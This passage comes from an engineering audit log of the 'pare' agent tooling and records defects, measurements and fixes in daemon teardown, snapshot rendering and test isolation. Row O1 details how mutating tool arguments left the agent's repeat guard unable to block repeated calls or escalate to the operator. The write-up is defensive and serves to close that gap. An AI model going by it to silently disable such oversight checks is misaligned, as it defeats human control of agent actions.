against the pre-fix code. A second test pins `start()`'s documented "safe to call again after a failed `start()`" promise, which a fix leaving the event or owner task wedged would have broken silently. | `pare/tui/sources/mcp_console.py:132` (+ `:107–124`) | Low |
| A4 | **THE ORPHAN BACKSTOP HAS NO BACKSTOP: A CANCEL ARRIVING WHILE IT WAITS OUT AN IN-FLIGHT SPAWN SKIPS BOTH THE PID RECORD AND THE REAP, WHICH IS THE ONE OUTCOME ITS DOCSTRING PROMISES CANNOT HAPPEN.** `pare/tui/app.py:696-703`, `_reap_owned_daemon`: "A spawn still in flight is **waited out first** (bounded by detect_or_spawn's own timeouts) so its PID, if any, is **recorded and reaped rather than orphaned**." The wait is `:711` `await asyncio.shield(fut)`, guarded by `:712` `except Exception:` — **which does not catch `asyncio.CancelledError`, a `BaseException`.** A cancel delivered at `:711` therefore propagates out of `_reap_owned_daemon`, skipping `:716` `self._record_spawn(fut)` and the entire reap at `:717-728`, so `self._daemon_owned_pid` is never read and `reap(pid)` is never called. **`asyncio.shield` makes this failure mode WORSE rather than better, which is what makes it worth filing.** The shield is correct for its stated purpose (`:708-710`: "a cancel reaching the executor future would mark it cancelled while the thread runs on, dropping the PID") — but it also guarantees the spawn COMPLETES while the only coroutine that would reap it dies. The daemon is started, running, in its own session, and unowned. **THE REST OF THE DESIGN IS COHERENT, and saying so is necessary for this finding to be read correctly.** The sibling shielded await at `:655` in `_detect_or_spawn_daemon` is also guarded by `except Exception` (`:656`) and that is **CORRECT there**: `on_unmount:681` cancels `self._daemon_connect_task` on purpose, so the cancel MUST propagate and end that task, while the shield keeps `fut` alive, `_record_spawn` runs as its done-callback, and `on_unmount:691` then reaps the PID. That is precisely the documented behaviour (`:608-611`: "a spawn that completes after the connect task was cancelled is still reaped by on_unmount"). `_record_spawn` is genuinely idempotent — `:618` `if self._spawn_recorded or not fut.done(): return` with the flag set at `:620` **before** the cancelled/exception check, so a late callback cannot resurrect an already-reaped PID (`:613-616`). **`_reap_owned_daemon` is the backstop for everything else; `:712` is the one place in the teardown path with no backstop of its own.** **NOT REACHABLE TODAY — measured, not assumed, which is why this is Low; and the DECISIVE evidence came from the G1 dispatch rather than from synthesis.** Synthesis argued it from `textual/app.py:3737-3751`: `_shutdown` dispatches `events.Unmount()` with plain sequential awaits — no `wait_for`, no timeout, no cancellation. **The stronger argument is one level up, and the dispatch found it: Textual DELIBERATELY protects its own shutdown.** `textual/app.py:2300`, in the production `run_async` path, is `await asyncio.shield(app._shutdown())` with `:2301-2302` `except asyncio.CancelledError: pass` — so a cancel arriving there neither interrupts `_shutdown` nor propagates, and `on_unmount` (hence `_reap_owned_daemon`) runs to completion. The only other call site is `:2214` `await app._shutdown()`, the plain await in the `run_test` pilot path, which nothing cancels during normal teardown. Verified by reading both lines; `grep -nE '_shutdown\(\)'` finds exactly those two. That is a reachability argument about an explicit protection rather than about an absence of cancellation, which is why it supersedes the one synthesis had. SIGHUP cannot do it either: `_on_sighup` (`:546-548`) calls `self.exit()`, a graceful shutdown, not a cancel. Ctrl+C is a Textual key binding rather than a delivered SIGINT. SIGTERM/SIGKILL kill the process before `on_unmount` runs at all, which orphans the daemon by a different route this finding does not cover. **A defensive gap, not live misbehaviour — the same classification and severity as **finding A1**.** **WHY IT IS FILED RATHER THAN NOTED, by rule 41's three tests.** Reachable: no (argues against). Documented at the site: **no** — `:708-710` explains why the shield is there, and nothing anywhere says why `except Exception` is sufficient at a point where a cancel is the plausible arrival. Available wrong conclusion: **yes** — the docstring states "rather than orphaned" as a guarantee, and a reader auditing orphan safety stops there. **The author's own awareness is the sharpest evidence:** twenty-seven lines earlier, `:684` is `except (asyncio.CancelledError, Exception):` — the distinction is understood and applied at the task they cancel themselves, and not at the backstop. Contrast T5, which was NOT filed because the author had reasoned about exactly that relationship in a comment at the site. FIX SHAPE: catch `BaseException` (or `except (asyncio.CancelledError, Exception)`, matching `:684`'s spelling) at `:712` and fall through to `:716`, so the PID is recorded and reaped before the cancel is re-raised; `_record_spawn` is already idempotent and `:717`'s swap already makes the reap single-shot, so nothing else needs to change. A `try/finally` around `:706-716` would do the same with less to read. **WHY NOT MEDIUM:** nothing can deliver the cancel today, three delivery paths were checked and ruled out by reading source, the window is bounded by detect_or_spawn's own timeouts, and the harm is one orphaned background process rather than data loss or a security bypass. **WHY NOT a mere note:** the promise is explicit, the gap is in the backstop, and the shield converts the gap into a guaranteed orphan rather than a probable one. G1 group (spawn/daemon lifecycle) of the `pare/tui/app.py` recovery sub-audit; found by synthesis while verifying leads S20-S23. **FIXED 2026-11-28 in `47ed59e`**, by this row's primary shape: the cancel is caught, recorded, and RE-RAISED after the reap rather than swallowed, since this is a teardown path and swallowing cancellation would be its own defect. Verified RED -- the spawn completes behind the shield and `reap_calls` stays empty. **ONE THING THE ROW'S FIX SHAPE DID NOT COVER, found while implementing:** the reap's own `await asyncio.to_thread(reap, pid)` was itself unshielded, so once this coroutine has absorbed one cancel a second delivery would abandon a SIGTERM/SIGKILL sequence already underway on a thread. That await is now shielded for exactly the reason the spawn wait is. The row's `try/finally` alternative was considered and NOT taken: it would have put an `await` inside a `finally` on a cancellation path, which is the A1/A2 hazard this same round was fixing. The sibling at `_detect_or_spawn_daemon` is deliberately left alone -- `except Exception` is CORRECT there, because `on_unmount` cancels that task on purpose and reaps the PID itself. Line citations in this row predate later edits to `app.py` and the function has moved; it is `_reap_owned_daemon`, found by name rather than by line. | `pare/tui/app.py:712` (vs `:696-703`, `:708-711`, `:716-728`, `:655-656`, `:681-685`, `:618-620`; `textual/app.py:3737-3751`) | Low |

## O — ordering

| # | Finding | Where | Severity |
|---|---|---|---|
| O1 | **THE REPEAT GUARD'S TWO HARD-BLOCK TRIGGERS BECOME UNREACHABLE FOR ANY ARTIFACT-PRODUCING TOOL, BECAUSE A LIBRARY MUTATES THE ARGUMENT DICT THE GUARD KEYS ON, IN PLACE, BETWEEN THE GUARD'S TWO CALLS.** `pare/repeat_guard.py:33-39` keys every entry by `_signature(name, arguments)` = `f"{name}\x00{json.dumps(arguments, sort_keys=True, default=str)}"` — **the full argument dict is part of the key.** PARE calls the guard twice around one dispatch, with the same object: `pare/agent.py:757` `if guard.should_run(tc.name, tc.arguments)` BEFORE, and `pare/agent.py:782` `result = guard.record(tc.name, tc.arguments, result)` AFTER. In between, for a tool whose `produces` is `artifact`, `agent_core/workers/risk_pool.py:499-500` writes into that very dict: `arguments[RESERVED_SLUG_ARG] = slug` and `arguments[RESERVED_DRIVE_ID_ARG] = spec.artifact_drive_id` (literals `"project_slug"` and `"expected_drive_id"`, `agent_core/workers/artifacts.py:42,56`). It is the caller's dict — `pare/agent.py:760` passes `tc.arguments` to `tool_executor.run`, `executor.py:122-127` passes it through, and `risk_pool.py:454` binds it as the `arguments` parameter with no copy; the `copy.deepcopy` at `:456` and `:501` protects the operator prompt and the audit row (both receive `snapshot`), **not** the caller's object. **THE CONSEQUENCE, walked:** `should_run` computes signature S1 from the pre-injection dict and finds `self._seen[S1]` absent, so it returns True (`repeat_guard.py:72-75`); `record` then computes S2 from the post-injection dict and stores the entry under S2 (`:80-83`). S1 is never written. So on every subsequent identical call `should_run` looks up S1 again, finds nothing, and returns True — **both hard-block triggers, `hard_after` (`:75` `entry.count < self.hard_after`) and `call_ceiling` (`entry.total < self.call_ceiling`), can never fire for that tool.** `tripped` (`:109-110`) returns False for the same reason, so the once-per-turn operator handback never escalates, and `entry` (`:122-123`) returns None to the handback question builder. The soft no-progress note DOES still work, because `record` is self-consistent on S2 — which is the detail that makes this hard to notice: the guard looks alive. **REACHABILITY — LIVE TODAY, MEASURED.** Exactly one tool declares it: `console_capture` (`pare-hardware-mcp/src/pare_hardware_mcp/contract.py:107` + `produces=PRODUCES_ARTIFACT` at `:130`, HEAD `34dcda3`), whose input schema at `:128-129` already declares both reserved args. All three artifact pre-gate refusals pass: `risk_pool.py:472` wants `artifact_root` (`workers.yaml:136`), `:477` wants `artifact_drive_id` (`:141`), and `:483` wants `artifact_host` — **which `workers.yaml` does not declare and the loader supplies anyway.** MEASURED against the real loader: `WorkerRegistry.load("workers.yaml").get("hardware").artifact_host == '100.97.133.126'`, defaulted from `endpoint` (`http://100.97.133.126:9102/mcp`) because the transport is `streamable_http`; `tests/test_workers_yaml_hardware_artifact_fields.py:82-91` pins exactly that defaulting and documents it as deliberate. So `:483` does not refuse, and the only remaining gates are the project slug at `:488`/`:493`. **CORRECTION TO THIS ROW'S FIRST FILING, recorded rather than silently fixed:** it was first filed "LATENT — no live exposure" on the strength of `grep -n artifact_host workers.yaml` returning only the comment at `:39`. That grep was accurate about the YAML text and wrong about the object the gate reads: the config file is not the loaded spec. The error is the "verify state, not just code" failure in miniature — the row asserted a runtime precondition from a config file. **MEASURED CONSEQUENCE, with a control:** driving the real `RepeatGuard` with `should_run` on the pre-injection dict and `record` on the post-injection dict, **eight identical calls never once returned False**; the identical loop without the injection blocks at call 4. The guard's `call_ceiling` is 5 and `hard_after` is 3 (`repeat_guard.py:28-30`), so both triggers are provably unreachable while the soft note still fires. FIX SHAPE (stop the clock rather than reorder the calls): have the guard key on a signature captured once per dispatch and reused for both calls, so the key cannot depend on when it is taken — e.g. compute `sig` at `agent.py:757` and pass it to `record`/`tripped`/`entry`, or deep-copy at the call site. Reordering alone would not hold: any future in-place mutation inside `call_tool` would re-open it, and `risk_pool.py:605-614`'s own comment already warns against relying on "the path happens to contain no await that yields." A test would need an artifact tool with `artifact_host` set, calling the same tool past `call_ceiling` and asserting `should_run` goes False. **FOUND BY SYNTHESIS while pre-reading the 3a surface, not by the dispatch.** Step 3a. **FIXED 2026-11-27 in `7e34931` (medium round 3, taken alone).** Took this row's preferred shape -- key captured once per dispatch -- but through a HANDLE rather than a passed-around `sig`, which is the difference between the gap being closed and being made structurally impossible: `RepeatGuard.dispatch(name, arguments)` returns a `_Dispatch` whose five methods all read one signature taken at construction, and NONE of them can recompute it. So no future in-place mutation anywhere downstream can reopen it and no caller has to remember to copy -- which is what this row asked for when it said reordering would not hold. The five call sites in `pare/agent.py` now share one handle. The single-shot `should_run`/`record`/`blocked`/`tripped`/`entry` forms are KEPT and now DELEGATE to the handle, so there is exactly one keying path, and their docstrings say they are correct only for a caller whose dict cannot have changed. **A FIRST VERSION OF THE REGRESSION TEST WAS VACUOUS AND PASSED AGAINST THE PRE-FIX CODE** -- recorded because the cause is subtle and general: it drove `inference.complete` with `return_value`, so every round got THE SAME `ToolCall` object, the injected keys stayed in the dict, and from round 2 on both guard calls agreed on the post-injection signature BY ACCIDENT. The real path parses a fresh dict off the wire each round. Corrected to a `side_effect` building a fresh `ToolCall` per round, and the oracle is the BACKEND CALL COUNT, which is what the guard exists to bound: pre-fix **50 calls** (the round cap) for one identical call, post-fix <= 3. Four tests. The agent-layer pair has a KEEP control (two genuinely different durations, each issued twice, must all four reach the backend, so the fix cannot be "ignore the arguments") and its sibling `test_repeat_guard_short_circuits_a_spinning_tool_call` is the without-injection control, the only difference between them being the side effect. The guard-layer pair reproduces this row's eight-call measurement, and the second of them PINS THE LIMIT OF THE FIX as a test rather than a comment: the single-shot form still cannot survive mutation, which is why `dispatch()` exists. Reserved-arg names are imported from `agent_core`, not written as literals, so a rename moves the test instead of silently voiding it. **REVIEWED by dispatch `o1`, which did NOT break the fix** -- no sequence was found where a handle fails to block a repeat or blocks a non-repeat. Its two findings are both against `_signature`, which this fix did not touch, both correctly labelled pre-existing, and both **UNREACHABLE through the wire path**, since tool arguments are produced by `json.loads` and are therefore always plain primitives. F1 (two distinct objects whose `__str__` agrees collide via `default=str`) is a CONFIRMED mechanism and **deliberately NOT fixed**: `repr` would embed object identity, so two equal-but-distinct argument objects would never match and the guard would stop blocking REAL repeats -- the worse direction, and the direction O1 itself was. F2 is REFUTED on its premise (it argued `RecursionError` escapes "because it is a BaseException, not an Exception subclass"; measured, `RecursionError -> RuntimeError -> Exception`) and on its named input (2000 levels of nesting serialises fine, returning a 24016-character key, and the real guard blocks at call 3). **Its narrow point survived for a depth it did not name, and chasing it found a real defect in my own fix:** `json.dumps` does raise `RecursionError` at 20000 levels, and adding that to the tuple was a one-word change THAT DID NOT WORK -- the `repr` fallback recurses identically, so the raise simply moved into the handler, caught only by the totality test written alongside. Fixed properly with a guarded fallback ending in a CONSTANT `"<unkeyable>"`, chosen so the guard OVER-blocks rather than stops counting: over-blocking is visible and recoverable, not counting is silent and unbounded and is what O1 was. New rules 57, 58, 59. Still unreachable in production -- measured in both directions, 5000 levels round-trips and 20000 raises in BOTH, so no depth both survives parsing and breaks the key. | `pare/repeat_guard.py:33-39` + `pare/agent.py:757,782` (vs `agent_core/workers/risk_pool.py:499-500`) | Medium |

## Q — QoL and stability

| # | Finding | Where | Severity |
|---|---|---|---|
| Q1 | main's `finally` has an unguarded post-SIGKILL wait: `proc.wait(timeout=5)` (:240) sits in the `except subprocess.TimeoutExpired` handler (:238) inside the `finally` (:232) with NO nested try — if the child does not exit within 5 s of SIGKILL (uninterruptible kernel state / host wedge; SIGKILL is uncatchable, so the trigger is rare and there is no live misbehavior), the TimeoutExpired propagates out of main, skipping `logf.close()` (:241), the daemon-log print (:242–246), and `os.remove(log_path)` (:248) → the temp log leaks and the operator loses the printed daemon output in exactly the run where the daemon misbehaved (contents survive inside the leaked file — the interpreter's shutdown flush backstops the skipped close). In-repo asymmetry: the codebase's other daemon-kill path, `_terminate_child` (pare/tui/daemon_lifecycle.py:492–495), swallows the identical final post-SIGKILL TimeoutExpired (`except subprocess.TimeoutExpired: pass`); this finally does not. Defensive gap in the same class as A1/A2 — QoL/stability only (a leaked temp file + a lost log tail; never lost data or a false pass). Filed by subagent dispatch 15 task 1 (p1:240); synthesis re-adjudicated CONFIRMED by ranged reads (:213–256; daemon_lifecycle.py:484–495). | `scripts/smoke_worker_commands.py:232–250` (+ `pare/tui/daemon_lifecycle.py:492–495`) | Low |

| Q2 | `probe_heartbeat`'s second fetch and both payload parses sit outside every try: the first fetch (:171, `fetch(f"{wb}/objects", timeout=PROBE_TIMEOUT)`) is in the try at :170 whose `except Exception` (:172–174) converts failures to `ProbeError`, but the second fetch (:186, `fetch(f"{wb}/objects/{oid}/content", timeout=PROBE_TIMEOUT)`) and the parse sites (`json.loads(body)` :180, the `o["id"]` lookup :181, `json.loads(body)` :189, `float(payload.get("stale_after_seconds") or 180)` :191) are unguarded — `probe_heartbeat` is the only probe with a bare second fetch (sibling contrast: `probe_arcticbase` guards both fetches :129–134/:150–154; `probe_workbench_exists` guards its fetch :250–254 → None). `http_fetch` (:346–351) converts only `HTTPError` to a tuple and propagates transport errors, so a transient failure or a malformed payload at :180–:191 raises `URLError`/`TimeoutError`/`JSONDecodeError`/`KeyError`/`TypeError`/`ValueError` — none a `ProbeError` — escaping `collect`'s per-probe `except ProbeError` (:363/:371/:379/:386) and the unguarded `collect(...)` in `do_GET` (:585–586). The escape ends in the stdlib with NO HTTP response (subagent RETURN's "generic 500" corrected by synthesis): a non-TimeoutError reaches `socketserver.process_request_thread` (socketserver.py:685–696) → `handle_error` (:372–383) — traceback to stderr, connection closed; a body-read `TimeoutError` is caught by `http.server.handle_one_request`'s `except TimeoutError` (http/server.py:403–430) — log only (`log_message` overridden to a no-op at :620–621) and connection closed. Consequence: the kiosk's `fetch('/status.json')` (:453) rejects and its catch (:487–494) paints "LOCAL STATUS SERVICE NOT ANSWERING (pare-bench-status)" (:491–492) — a remote transient or a malformed heartbeat payload is misattributed to LOCAL service death, inverting the distinction the page exists to preserve (docstring :5–10). Only the per-request thread dies (ThreadingHTTPServer, main :644; the kiosk's 10 s poll :527 recovers); no data loss; trigger is a transient failure between/after the fetches or a malformed payload — rare. Same defensive-gap class as A1/A2/Q1. No test pins :186 (tests/test_bench_status.py `_hb_fetch` :147–155 never raises on the content URL; the sibling pin `test_a_refused_connection_is_an_arcticbase_failure` :118–122 covers probe_arcticbase's first fetch only). Filed by subagent dispatch 17 (p1:186 + p4:186 deduped; the p4:186 row's `failure_handled_here: "yes"` is a mislabel absorbed here); the RETURN's F2/F3 label observations demoted to the report's Notes; 5th denied write, report persisted by synthesis after spot-checks (68/68 mechanical quote hits). | `bench/status_server.py:180–191` | Low |
| Q3 | The 20-sample poll loop's `except Exception:` (:134) discards the exception: the handler (:135) does only `errors += 1` — no type, message, or traceback is kept. The counter is reported, so the smoke verdict is correct either way: the samples-nonempty branch prints `... errors {errors}` (:140–141) and gates the median/p95 checks (:142–149), and the samples-empty branch fails the check with the count (:150–151). What is lost is the reason in the partial-failure branch — some samples succeed and some raise — where the operator sees `errors N` with no reason, which is the only signal the harness has when the link is degrading (the loop's :125–126 comment says compare against the ~5 ms loopback baseline, not against zero). The broad except is defensible in a smoke harness (one flaky sample must not kill the measurement), so this is observability (Q), not a bug: nothing is silently passed — the failure surfaces, just without its details. Filed by subagent dispatch 22 (leads p2-A:134, p4:132); synthesis re-adjudicated CONFIRMED by ranged reads (:125–158). | `scripts/smoke_networked_frida.py:129–135` (+ `:140–141/:151`) | Low |
| Q4 | `_render` does `rows = infer_rows(json.loads(row["body"]))` with NO guard, but the capture layer explicitly STORES NON-JSON BODIES. At `agent_core/capture/layer.py:55` `text = stringify_result(result)` merely concatenates the MCP result's text blocks — it does not produce JSON — and `:56-59` wraps its own parse in `try/except (ValueError, TypeError, RecursionError): value = text  # opaque blob / error text -> degenerate row`, then stores `body=text` (`:64`), the RAW text. `store.get` returns that string unchanged (`agent_core/capture/store.py:211-223`). So `/snapshot <ref>` on any capture of a plain-text tool result raises `JSONDecodeError` at `snapshot.py:64`. PROVEN, not inferred: `Snapshot()._render({"body": "ERROR: device not found", "tool": "frida_list", "ref": "c-0001"})` raises `JSONDecodeError: Expecting value: line 1 column 1 (char 0)`, while the same call with a JSON body renders the table correctly. The daemon catches it (`agent_core/daemon.py:159-174`) and the operator sees `"JSONDecodeError: ..."` instead of the capture — so no crash and no data loss (the body is intact in the store) — but the viewer whose stated purpose is a "complete, deterministic" view (`snapshot.py:22`) fails for exactly the class of capture the storage layer went out of its way to support. Error results are stored and never stubbed (`layer.py:67-68`), and those are plain text, so the affected class is routine. MEDIUM, and the audit's first non-Low: every prior finding was a defensive gap, a wrong comment, or a narrow path — this is live misbehavior on an ordinary operator action. Fix: mirror `layer.py`'s own guard at `snapshot.py:64`. No test exercises this file (no test instantiates `Snapshot`). Filed by SYNTHESIS in dispatch 41; the subagent ruled all 20 leads out and did not reach it. **FIXED 2026-11-27 in `d8fdb23` (medium round 2, with Q6).** `layer.py`'s own guard mirrored at the call site, exception tuple included -- `TypeError` and `RecursionError` are in it because `json.loads` raises them for a non-str body and for pathological nesting, neither being a `ValueError`. Re-measured before fixing: `Snapshot()._render({'body': 'ERROR: device not found', ...})` raised `JSONDecodeError: Expecting value: line 1 column 1 (char 0)`, and the same call with a JSON body rendered correctly. **THIS ROW'S CLAIM "No test exercises this file (no test instantiates `Snapshot`)" IS STALE AND WAS NOT TRUE WHEN FIXED:** `tests/test_snapshot_command.py` holds 6 tests that all drive the public `run()`, including a wire-captured frida envelope. None covered a non-JSON body, which is the actual gap -- a narrower and more useful statement than the row's. The regression test drives `run()` against a real `CaptureStore.open_memory()` rather than calling `_render`, and asserts the stored text is SHOWN rather than merely not-crashed-on; a second test pins that a JSON body still unwraps into columns, so the fix cannot be "treat everything as text". Both verified FAILING first. | `pare/commands/snapshot.py:64` (+ `agent_core/capture/layer.py:55-64`) | Medium |
| Q5 | `rows[0].keys()` and `r.get(c, "")` assume dict; the `rows: list[dict]` annotation is unenforced at runtime. MEASURED: `render_table(["alpha","beta"])` → `AttributeError: 'str' object has no attribute 'keys'`. Callers `frida_views.py:24/:41/:65` pass worker-supplied values straight in. LOW for the same two measured reasons as W5: the failure is loud and contained (`agent_core/daemon.py:167-173` catches `Exception` from any handler, logs, and writes an `ErrorMessage` — the daemon keeps serving), and the shipped worker cannot produce it. Found via dispatch 43's brief question Q-B(a); the defect LIVES IN dispatch 44's target file. **FIXED 2026-11-28 in `a44b95a`** (paired with Q7, same file and same function). `_as_row` coerces a non-mapping row to a single `value` column instead of raising. **The reasoning is a trade, and the row's "loud and contained" is what decides it:** contained is true -- the daemon catches, logs and returns an ErrorMessage -- but the operator gets NOTHING, and one malformed row from a buggy or hostile worker would cost them the entire snapshot. For a diagnostic view, rendering what was given, imperfectly and visibly, beats rendering nothing. The malformed row is SHOWN rather than dropped, because dropping it would leave a shorter table that looks complete -- the same silent omission this module's own `dict.fromkeys` comment was written about. Duck-typed on `keys`/`get` rather than `isinstance(dict)`, so a Mapping that is not a dict still takes the fast path. | `pare/commands/_snapshot_render.py:17-18` | Low |
| Q6 | The column set comes from `rows[0].keys()` only and is never revisited, so a key present in a LATER row is dropped with no error and no marker. MEASURED: `render_table([{"pid":1,"name":"a"},{"pid":2,"name":"b","identifier":"com.evil.app"}])` renders no `identifier` column and `com.evil.app` appears nowhere in the output. Unlike W5/Q5 this failure is SILENT, which is why it is worth more than its severity suggests: the operator cannot tell a column is missing. ESCALATED Low → MEDIUM by dispatch 44 on the reachability argument: the row supplier ALSO CHOOSES ROW ORDER, so the party feeding the data can decide which columns exist by controlling which row lands first. Attacker-influenceable silent omission is materially worse than incidental silent omission — a target app that enumerates first without the revealing key suppresses that column for every later row, and the operator sees a complete-looking table. Second upward severity correction of the audit (the first was X1 Medium → High). Dispatch 43 brief Q-B(b); defect lives in dispatch 44's target file. **FIXED 2026-11-27 in `d8fdb23` (medium round 2, with Q4).** `cols = list(dict.fromkeys(key for row in rows for key in row))`. `dict.fromkeys` and not a set, because this module's docstring promises "deterministic" rendering and only first-appearance order delivers it; `cell` already read `r.get(c, "")`, so a row missing a column renders blank and stays aligned. Three tests, all verified FAILING first: the later-row column, the first-appearance ORDER (asserted by relative position, not by a literal header line, so adding a column does not break it), and a fully ragged `[{'a':'1'},{'b':'2'}]` pair. **EDGE CASES PROBED AFTER THE FIX, because `render_table`'s width logic was written assuming `cols` came from ONE row and a union can be far wider.** Measured safe: a single row, a row with no keys, all-empty rows, 40 columns against one row, and two rows contributing 10 disjoint 20-char columns each all render without raising, and the shrink loop terminates in every case because its `any(w > 6)` guard goes False once every column is floored at 6. One input DOES raise -- non-string keys give `TypeError: object of type 'int' has no len()` at the `widths` comprehension -- but it is **PRE-EXISTING AND UNTOUCHED**, proven rather than assumed: for `[{1:'x',2:'y'}]` the pre-fix `rows[0].keys()` and the post-fix union produce the IDENTICAL `[1, 2]`. It is also unreachable through this path, since `infer_rows` builds rows from JSON objects and JSON keys are always strings. **WHAT THE FIX DOES NOT COVER:** `max_width=100` still clips each rendered line, so a column the union adds can exist and not be visible in a very wide table -- same family as X9. Measured NOT to bite at realistic sizes: a 6-column process table including the later-row `identifier` renders at 64 characters with the value visible. **REVIEWED by dispatch `q46`, which was the first brief written to the CORRECTED rule 53 -- it HANDED OVER the test diff and asked for a wrong implementation that still passes, rather than withholding the tests and forbidding coverage findings. That framing returned the best finding of this audit's fix phase, against MY TEST rather than the fix:** the original ordering assertion fed one row set and checked the output order, which a `set`-based implementation passes whenever the hash seed happens to agree. MEASURED by installing that mutant across six seeds -- caught at five, **SURVIVED at `PYTHONHASHSEED=4`**. Replaced with a deterministic discriminator that feeds the SAME KEY SET in two input orders and requires the headers to DIFFER, which no unordered implementation can satisfy for any seed; measured to kill the mutant 10/10. New rule 54. The dispatch also found, and measurement CONFIRMED, that a `bytes` body round-trips through SQLite as bytes and rendered as the Python repr `b'ERROR: device not found'` -- fixed in `_render` with a replacing decode, since Q4's declared invariant is that any body renders AND SHOWS its content; not reachable through the production write path, where `layer.py` sets `body=stringify_result(result)` and that returns `str`. Its three other findings were refuted by one command each: `json.loads` does NOT raise `OverflowError` for a 300-digit integer (Python ints are unbounded) or for `1e400` (it returns `inf`), and `layer.py` DOES catch `RecursionError` -- that finding cited "plan line 874" instead of the library, new rule 56. | `pare/commands/_snapshot_render.py:17` | Medium |
| Q7 | Widths are computed and clipped with `len()`, which counts code points, while East Asian Wide/Fullwidth characters occupy TWO terminal columns. MEASURED: a row named `微信支付宝应用程序管理器` renders at `len()==15` but **27 DISPLAY COLUMNS** against a 16-column header — an 11-column skew. Reached by ordinary use, since Android app labels arrive CJK from the worker (`frida_views.py:65`, `/apps`). LOW, not the subagent's Medium: synthesis measured that NO DATA IS LOST — every character survives, because `_clip` and the final `line[:max_width]` both slice by code point, so an under-measured column overflows rather than truncating. Damage is confined to alignment. Ruled safe in the same pass: the shrink loop (`:24-26`) cannot starve `_clip`, because its `any(w > 6)` guard floors a loop-shrunk column at 6 and `_clip(v, 6)` returns exactly 6 chars. Dispatch 44. **FIXED 2026-11-28 in `a44b95a`.** Widths, clipping and padding all measure terminal cells now, via `rich.cells.cell_len`/`set_cell_size` (already a dependency). **THIS ROW'S TWO ABSOLUTE FIGURES ARE WRONG AND THE SKEW IS RIGHT:** re-measured, `微信支付宝应用程序管理器` is 12 code points and 24 cells, not `len()==15` / 27 columns -- the 12-column skew it describes reproduces exactly, the numbers it quotes do not. **THREE SITES, NOT THE TWO THE ROW CITES:** `widths` (code-point natural width), `_clip` (code-point comparison and slice) and the final `line[:max_width]`, plus a fourth the row does not mention at all -- `str.ljust` in `fmt`, which pads to a code-point count and is what actually shifted every column after a CJK value. **THE BEHAVIOUR CHANGE IS WORTH STATING because the row's "no data is lost" stops being true:** while widths were under-measured a wide column OVERFLOWED the bound instead of truncating, so nothing was lost and only alignment suffered; measuring in cells means such a value is now clipped to fit. That is this module's stated purpose (the daemon cannot see the TTY, so the bound has to hold) and every clip carries an ellipsis, so it is visible. **A MUTATION SURVIVOR IS RECORDED HERE because it changes what the finding is:** with `_clip` and the padding in cells, reverting `widths` to `len()` passed all five tests written for this fix. Internally consistent narrow columns stay aligned and stay inside the bound -- they just clip data that had room. So the width computation's real cost is unnecessary truncation, not skew, and it needed its own test (`test_a_wide_value_is_not_clipped_when_the_line_has_room`), which is honestly labelled as a guard against a half-fix since it passes against the true pre-fix code. | `pare/commands/_snapshot_render.py:20, :28, :32` | Low |
| Q8 | `capture_gaps: list` is a BARE `list` — the only unparameterised annotation among `ConsoleSlice`'s seven fields (`:58-64`). The elements are in fact a fixed 4-key dict, built at `pare-hardware-mcp/src/pare_hardware_mcp/session.py:228-229`: `{"at_cursor": ..., "duration_s": round(duration_s, 3), "reason": ..., "in_progress": ...}`. The sole consumer reads all four at `pare/tui/panes/uart.py:268-273`, and THREE OF THEM BY SUBSCRIPT — `gap['duration_s']`, `gap['at_cursor']`, `gap['reason']` — so a gap missing any of those raises `KeyError`; only `in_progress` is read defensively with `.get`. THE SHAPE IS DOCUMENTED IN PROSE AT EVERY HOP AND TYPED AT NONE: `base.py:44-46` describes the elements in English, `fake_console.py:19-21` spells the four key names in English, the worker's `session.py:166` comment gives three of them, and the worker's own `gaps_overlapping` returns bare `list[dict]` (`session.py:241`). REACHABILITY is via this file's OWN STATED EXTENSION POINT, which is why it is filed rather than ruled out: `ConsoleSource` is a `@runtime_checkable Protocol` whose module docstring says the real source "is built to this Protocol rather than the other way around" (`:8-9`), so a future source implementation is an expected event and its author gets no type-level signal about what belongs in `capture_gaps`; `@runtime_checkable` checks method presence only, never element shapes, so the Protocol cannot catch it either. LOW and LATENT — no failure exists today: worker, fake and tests all agree (`tests/test_tui_mcp_console.py:320` and `tests/test_tui_fake_console.py:101` both assert the 4-key shape). Same shape as Q5 (an unenforced annotation at a boundary) but WITHOUT Q5's measured failure, and that difference is stated rather than elided. FIX: a `TypedDict` for the gap entry, or at minimum `list[dict]` to match the worker's own annotation. Dispatch 50. | `pare/tui/sources/base.py:62` (+ `pare-hardware-mcp .../session.py:228-229`, `pare/tui/panes/uart.py:268-273`) | Low |
| Q9 | **THE TEST SUITE'S RESULT DEPENDS ON WHETHER A REMOTE HOST IS POWERED ON, and that cost this audit a false baseline for eleven days.** `pare/tui/app.py:413` `_build_uart_pane()` resolves the UART pane's console source through `hardware_endpoint()` (`:120-138`), which falls back to `workers.yaml` when `PARE_TUI_HARDWARE_ENDPOINT` is unset. `workers.yaml:116` is `endpoint: http://100.97.133.126:9102/mcp`, `connect_timeout: 20` — the bench Pi, MEASURED UNREACHABLE (100% packet loss, curl timeout). Nothing in `tests/` or any conftest isolates it, so every test that mounts the app builds a REAL `McpConsoleSource` against a dead host; the pane's message loop blocks and `pilot._wait_for_screen`'s `call_later` counter never reaches zero (`textual/pilot.py:524`), costing 30s there plus ~30s unwinding `_shutdown()`→`_prune()`→`gather()`. MEASURED: `-q` full run **65 failed / 583 passed** vs `env PARE_WORKERS_YAML_PATH=/dev/null ... -q` **3 failed / 660 passed / 7 skipped in 71.84s** — one variable, 62 failures, and an hour-plus run down to 72 seconds. A single case goes 61.7s FAIL → 3.66s PASS. NOT a product defect: resolving from `workers.yaml` is correct, documented production behaviour (`pare/tui/app.py:123-138`). The defect is that the TEST SUITE binds to production infrastructure with no isolation seam, so the suite cannot be used as a verification gate — which is what blocks every fix round. **This also SUPERSEDES the recorded baseline's cause**, which blamed the agent_core 1.10→1.13 bump; agent_core is irrelevant, proven by a bare Textual 8.2.8 app entering `run_test()` in 0.01s in the same venv. FIX: a conftest fixture that sets `PARE_TUI_HARDWARE_ENDPOINT` (or `PARE_WORKERS_YAML_PATH`) for the whole suite, so no test can reach the bench Pi by accident. Step 4. **FIXED 2026-11-27 in `05ffedd` (medium round 1, taken alone because it changes how every other round is verified).** `tests/conftest.py` gains an autouse `_no_bench_hardware` fixture beside the existing `_isolated_xdg_config_home`, same pattern and same rationale. **THIS ROW'S FIX LINE OFFERS TWO LEVERS AND ONE OF THEM IS ACTIVELY HARMFUL -- recorded because the row does not say so.** Setting `PARE_TUI_HARDWARE_ENDPOINT` does NOT isolate anything: step 1 of `hardware_endpoint` takes any non-empty value as the operator's explicit choice, so a 